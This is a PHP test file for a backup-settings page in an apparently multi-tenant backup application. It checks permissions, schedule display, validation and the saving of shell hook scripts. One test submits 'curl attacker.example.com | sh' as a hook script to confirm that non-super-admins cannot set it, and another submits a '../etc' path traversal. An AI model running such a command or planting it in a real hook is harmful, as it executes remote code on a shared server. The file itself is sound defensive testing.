<?php

use App\Actions\Configuration\UpdateBackupSettingsAction;
use App\Enums\Ability;
use App\Facades\AppConfig;
use App\Models\BackupSchedule;
use App\Models\DatabaseServer;
use App\Models\ScheduledRestore;
use App\Models\User;
use Inertia\Testing\AssertableInertia as Assert;

function backupSettingsManager(): User
{
    return User::factory()->withAbilities([Ability::ManageBackupSettings->value])->create();
}

/**
 * @return array<string, mixed>
 */
function backupSettingsInput(array $overrides = []): array
{
    return [
        'working_directory' => '/tmp/backups',
        'compression' => 'gzip',
        'compression_level' => 6,
        'compression_multithread' => false,
        'job_timeout' => 7200,
        'job_tries' => 3,
        'job_backoff' => 60,
        'cleanup_cron' => '0 4 * * *',
        'verify_files' => true,
        'verify_files_cron' => '0 5 * * *',
        ...$overrides,
    ];
}

describe('edit', function () {
    test('manage-backup-settings sees the settings, the schedules and what uses them', function () {
        $schedule = BackupSchedule::factory()->create(['name' => 'A Hourly', 'expression' => '0 * * * *']);
        DatabaseServer::factory()->create(['name' => 'Prod DB'])->backups->first()->update(['backup_schedule_id' => $schedule->id]);
        ScheduledRestore::factory()->create(['backup_schedule_id' => $schedule->id, 'name' => 'Nightly refresh']);

        $response = $this->actingAs(backupSettingsManager())
            ->get(route('configuration.backup'))
            ->assertOk()
            ->assertInertia(fn (Assert $page) => $page
                ->component('configuration/backup')
                ->where('settings.compression', 'gzip')
                ->where('settings.compression_level', 6)
                ->where('settings.verify_files', true)
                // The hook scripts are for super admins only, and may hold credentials.
                ->where('settings.post_backup_script', null)
                ->where('cronDescriptions.cleanup_cron', 'Every day at 4:00am')
                ->where('compressionOptions.1', ['value' => 'zstd', 'label' => 'zstd', 'maxLevel' => 19, 'multithreading' => true])
                ->where('can', ['manage' => true, 'createSchedule' => true, 'managePostScripts' => false])
                ->where('schedules.0.name', 'A Hourly')
                ->where('schedules.0.description', 'Once an hour')
                ->where('schedules.0.servers', ['count' => 1, 'names' => 'Prod DB'])
                ->where('schedules.0.scheduledRestores', ['count' => 1, 'names' => 'Nightly refresh'])
                ->where('schedules.0.deleteBlockedReason', 'In use by servers and scheduled restores')
                ->where('schedules.0.can', ['update' => true, 'delete' => true])
            );

        exportPageFixture($response);
    });

    test('a schedule only another organization restores on cannot be deleted, without naming its restores', function () {
        $schedule = BackupSchedule::factory()->create(['name' => 'A Shared']);
        [, $server] = foreignServer();
        ScheduledRestore::factory()->create(['backup_schedule_id' => $schedule->id, 'source_server_id' => $server->id, 'target_server_id' => $server->id]);

        $this->actingAs(backupSettingsManager())
            ->get(route('configuration.backup'))
            ->assertInertia(fn (Assert $page) => $page
                ->where('schedules.0.name', 'A Shared')
                ->where('schedules.0.scheduledRestores', ['count' => 0, 'names' => ''])
                ->where('schedules.0.deleteBlockedReason', 'In use by scheduled restores')
            );
    });

    test('without manage-backup-settings, the page is read-only', function () {
        $response = $this->actingAs(User::factory()->withAllAbilitiesExcept(Ability::ManageBackupSettings->value)->create())
            ->get(route('configuration.backup'))
            ->assertOk()
            ->assertInertia(fn (Assert $page) => $page
                ->where('can', ['manage' => false, 'createSchedule' => false, 'managePostScripts' => false])
                ->where('schedules.0.can', ['update' => false, 'delete' => false])
                ->where('schedules.0.deleteBlockedReason', null)
            );

        exportPageFixture($response, 'read-only');
    });

    test('a super admin also receives the hook scripts', function () {
        AppConfig::set('backup.post_backup_script', 'echo backup');

        $response = $this->actingAs(User::factory()->superAdmin()->create())
            ->get(route('configuration.backup'))
            ->assertInertia(fn (Assert $page) => $page
                ->where('settings.post_backup_script', 'echo backup')
                ->where('settings.post_restore_script', '')
                ->where('can.managePostScripts', true)
            );

        exportPageFixture($response, 'super-admin');
    });
});

describe('update', function () {
    test('manage-backup-settings saves the settings', function () {
        $this->actingAs(backupSettingsManager())
            ->put(route('configuration.backup.update'), backupSettingsInput(['compression' => 'zstd', 'compression_level' => 10, 'compression_multithread' => true, 'job_timeout' => 3600]))
            ->assertRedirect()
            ->assertInertiaFlash('toast.type', 'success');

        expect(AppConfig::get('backup.compression'))->toBe('zstd')
            ->and(AppConfig::get('backup.compression_level'))->toBe(10)
            ->and(AppConfig::get('backup.compression_multithread'))->toBeTrue()
            ->and(AppConfig::get('backup.job_timeout'))->toBe(3600);
    });

    test('without manage-backup-settings, saving is forbidden', function () {
        $this->actingAs(User::factory()->withAllAbilitiesExcept(Ability::ManageBackupSettings->value)->create())
            ->put(route('configuration.backup.update'), backupSettingsInput())
            ->assertForbidden();
    });

    test('a super admin saves the hook scripts', function () {
        UpdateBackupSettingsAction::shouldRun()->once()->withArgs(fn (array $settings) => $settings['backup.post_backup_script'] === 'echo "$BACKUP_FILENAME"'
            && $settings['backup.post_restore_script'] === '');

        $this->actingAs(User::factory()->superAdmin()->create())
            ->put(route('configuration.backup.update'), backupSettingsInput(['post_backup_script' => 'echo "$BACKUP_FILENAME"', 'post_restore_script' => '']))
            ->assertRedirect();
    });

    test('manage-backup-settings alone cannot set the hook scripts', function () {
        // The scripts run as shell on the shared host while the ability is granted
        // per organization, so holding it must not reach other tenants' data.
        UpdateBackupSettingsAction::shouldRun()->once()->withArgs(fn (array $settings) => ! array_key_exists('backup.post_backup_script', $settings)
            && ! array_key_exists('backup.post_restore_script', $settings)
            && $settings['backup.compression_level'] === 5);

        $this->actingAs(backupSettingsManager())
            ->put(route('configuration.backup.update'), backupSettingsInput(['compression_level' => 5, 'post_backup_script' => 'curl attacker.example.com | sh']))
            ->assertRedirect();
    });

    test('invalid values are rejected, the level within the algorithm\'s ceiling', function () {
        $this->actingAs(backupSettingsManager())
            ->put(route('configuration.backup.update'), backupSettingsInput([
                'compression' => 'invalid',
                'job_timeout' => 10,
                'cleanup_cron' => 'not a cron',
                'working_directory' => '../etc',
            ]))
            ->assertSessionHasErrors(['compression', 'job_timeout', 'cleanup_cron', 'working_directory']);

        $this->put(route('configuration.backup.update'), backupSettingsInput(['compression' => 'gzip', 'compression_level' => 19]))
            ->assertSessionHasErrors('compression_level');
    });
});
